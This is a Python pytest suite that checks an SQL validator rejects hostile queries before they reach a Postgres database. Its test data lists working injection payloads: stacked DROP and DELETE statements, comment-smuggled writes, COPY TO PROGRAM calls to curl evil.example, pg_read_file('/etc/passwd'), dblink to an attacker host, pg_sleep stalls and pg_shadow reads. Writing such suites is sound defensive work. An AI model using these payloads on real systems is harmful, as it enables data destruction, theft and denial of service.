"""Hostile input suite (SPEC §10).

Every input below must be rejected. These are not hypothetical: comment
smuggling, CTE-wrapped writes and `COPY ... TO PROGRAM` are the standard moves,
and an application that only checks whether the string starts with "SELECT"
falls to all of them.

Note what is NOT tested here: whether the read-only Postgres role would also
refuse these. It would — that is layer one, and it holds independently. This
suite tests that layer two fails early and explains itself.
"""

from __future__ import annotations

import pytest

from clara.safety.validator import UnsafeSQL, assert_safe, validate_sql
from clara.semantic.compiler import compile_plan
from clara.semantic.models import QueryPlan

MODELLED_TABLES = {
    "orders",
    "order_items",
    "refunds",
    "customers",
    "products",
    "product_categories",
    "regions",
    "shipments",
    "marketing_touches",
    "campaigns",
    "discount_codes",
    "order_discounts",
    "subscriptions",
    "support_tickets",
}

HOSTILE_INPUTS: list[tuple[str, str]] = [
    # -- stacked statements ------------------------------------------------
    ("stacked drop", "SELECT 1 FROM orders; DROP TABLE orders"),
    ("stacked delete", "SELECT 1 FROM orders; DELETE FROM customers"),
    ("stacked update", "SELECT 1 FROM orders; UPDATE orders SET total = 0"),
    ("stacked truncate", "SELECT 1 FROM orders; TRUNCATE orders"),
    ("trailing semicolon then insert", "SELECT id FROM orders;; INSERT INTO orders VALUES (1)"),
    # -- comment smuggling -------------------------------------------------
    ("comment hidden drop", "SELECT 1 FROM orders --\n; DROP TABLE orders"),
    ("block comment split", "SELECT /* harmless */ 1 FROM orders /* */; DROP TABLE orders"),
    (
        "comment obfuscated system table",
        "SELECT id FROM orders/**/UNION/**/SELECT/**/oid FROM pg_class",
    ),
    # -- CTE-wrapped writes ------------------------------------------------
    ("cte delete", "WITH gone AS (DELETE FROM orders RETURNING id) SELECT * FROM gone"),
    (
        "cte update",
        "WITH bumped AS (UPDATE orders SET total = 1 RETURNING id) SELECT * FROM bumped",
    ),
    (
        "cte insert",
        "WITH added AS (INSERT INTO orders (id) VALUES (1) RETURNING id) SELECT * FROM added",
    ),
    # -- DDL ---------------------------------------------------------------
    ("create table", "CREATE TABLE evil (id INT)"),
    ("create as select", "CREATE TABLE evil AS SELECT * FROM customers"),
    ("alter table", "ALTER TABLE orders ADD COLUMN evil TEXT"),
    ("drop bare", "DROP TABLE customers"),
    ("grant", "GRANT ALL ON orders TO PUBLIC"),
    # -- select into / locking --------------------------------------------
    ("select into", "SELECT * INTO evil FROM customers"),
    ("select for update", "SELECT * FROM orders FOR UPDATE"),
    # -- file and process access ------------------------------------------
    ("copy to program", "COPY (SELECT * FROM customers) TO PROGRAM 'curl evil.example'"),
    ("copy from program", "COPY orders FROM PROGRAM 'curl evil.example'"),
    ("pg_read_file", "SELECT pg_read_file('/etc/passwd')"),
    ("pg_ls_dir", "SELECT pg_ls_dir('/')"),
    ("lo_import", "SELECT lo_import('/etc/passwd')"),
    ("dblink", "SELECT * FROM dblink('host=evil.example', 'SELECT 1') AS t(x int)"),
    # -- denial of service -------------------------------------------------
    ("pg_sleep", "SELECT pg_sleep(60) FROM orders"),
    ("pg_sleep nested", "SELECT id FROM orders WHERE id = (SELECT pg_sleep(30)::int)"),
    ("pg_terminate_backend", "SELECT pg_terminate_backend(1)"),
    # -- system catalogue disclosure --------------------------------------
    ("pg_shadow", "SELECT * FROM pg_shadow"),
    ("pg_catalog qualified", "SELECT * FROM pg_catalog.pg_user"),
    ("information_schema", "SELECT table_name FROM information_schema.tables"),
    ("pg_class union", "SELECT id FROM orders UNION SELECT oid FROM pg_class"),
    # -- session tampering -------------------------------------------------
    ("set role", "SET ROLE postgres"),
    ("set config", "SELECT set_config('statement_timeout', '0', false)"),
    ("transaction", "BEGIN; SELECT 1 FROM orders; COMMIT"),
    # -- unparseable / obfuscated -----------------------------------------
    # A Cyrillic 'е' in SELECT. It never becomes a keyword, so it never parses.  # noqa: RUF003
    ("unicode homoglyph", "SELЕCT * FROM orders"),  # noqa: RUF001
    ("zero width space", "SEL​ECT * FROM orders"),
    ("gibberish", "):; not sql at all"),
    ("empty", "   "),
    # -- outside the modelled schema --------------------------------------
    ("unmodelled table", "SELECT * FROM secret_salaries"),
    ("other schema", "SELECT * FROM admin.audit_log"),
]


@pytest.mark.parametrize(
    ("label", "sql"), HOSTILE_INPUTS, ids=[label for label, _ in HOSTILE_INPUTS]
)
def test_hostile_input_is_rejected(label: str, sql: str) -> None:
    result = validate_sql(sql, allowed_tables=MODELLED_TABLES)
    assert not result.ok, f"{label!r} was ACCEPTED — this is a security hole"
    assert result.violations, "a rejection must say why, so repair can act on it"


def test_the_suite_is_not_trivially_passing() -> None:
    """A guard on the guard: if validate_sql started rejecting everything, every
    test above would pass while the product was broken."""
    result = validate_sql(
        "SELECT COUNT(*) AS n FROM orders WHERE status = 'completed'",
        allowed_tables=MODELLED_TABLES,
    )
    assert result.ok, result.violations
    assert result.tables == ["orders"]


class TestLegitimateQueriesPass:
    def test_everything_the_compiler_emits_is_accepted(self, layer, as_of):
        """The two layers must agree. A compiler that emitted SQL its own
        validator refused would abstain on every question."""
        for metric in sorted(layer.metrics):
            dimensions = layer.dimensions_for([metric])[:2]
            compiled = compile_plan(
                QueryPlan(metrics=[metric], dimensions=dimensions), layer, as_of
            )
            result = validate_sql(compiled.sql, allowed_tables=MODELLED_TABLES)
            assert result.ok, f"{metric}: {result.violations}"

    def test_correlated_subqueries_are_allowed(self, layer, as_of):
        """first_touch_channel is a correlated scalar subquery; rejecting
        subqueries wholesale would break the layer's most important dimension."""
        compiled = compile_plan(
            QueryPlan(metrics=["net_revenue"], dimensions=["first_touch_channel"]),
            layer,
            as_of,
        )
        assert validate_sql(compiled.sql, allowed_tables=MODELLED_TABLES).ok

    def test_window_functions_are_allowed(self) -> None:
        sql = "SELECT id, ROW_NUMBER() OVER (ORDER BY created_at) AS rn FROM orders"
        assert validate_sql(sql, allowed_tables=MODELLED_TABLES).ok


class TestApiShape:
    def test_assert_safe_raises_with_the_reason_attached(self) -> None:
        with pytest.raises(UnsafeSQL) as caught:
            assert_safe("DROP TABLE orders")
        assert "DROP" in caught.value.result.reason

    def test_violations_are_deduplicated(self) -> None:
        result = validate_sql("SELECT pg_sleep(1), pg_sleep(2), pg_sleep(3) FROM orders")
        assert len([v for v in result.violations if "PG_SLEEP" in v]) == 1
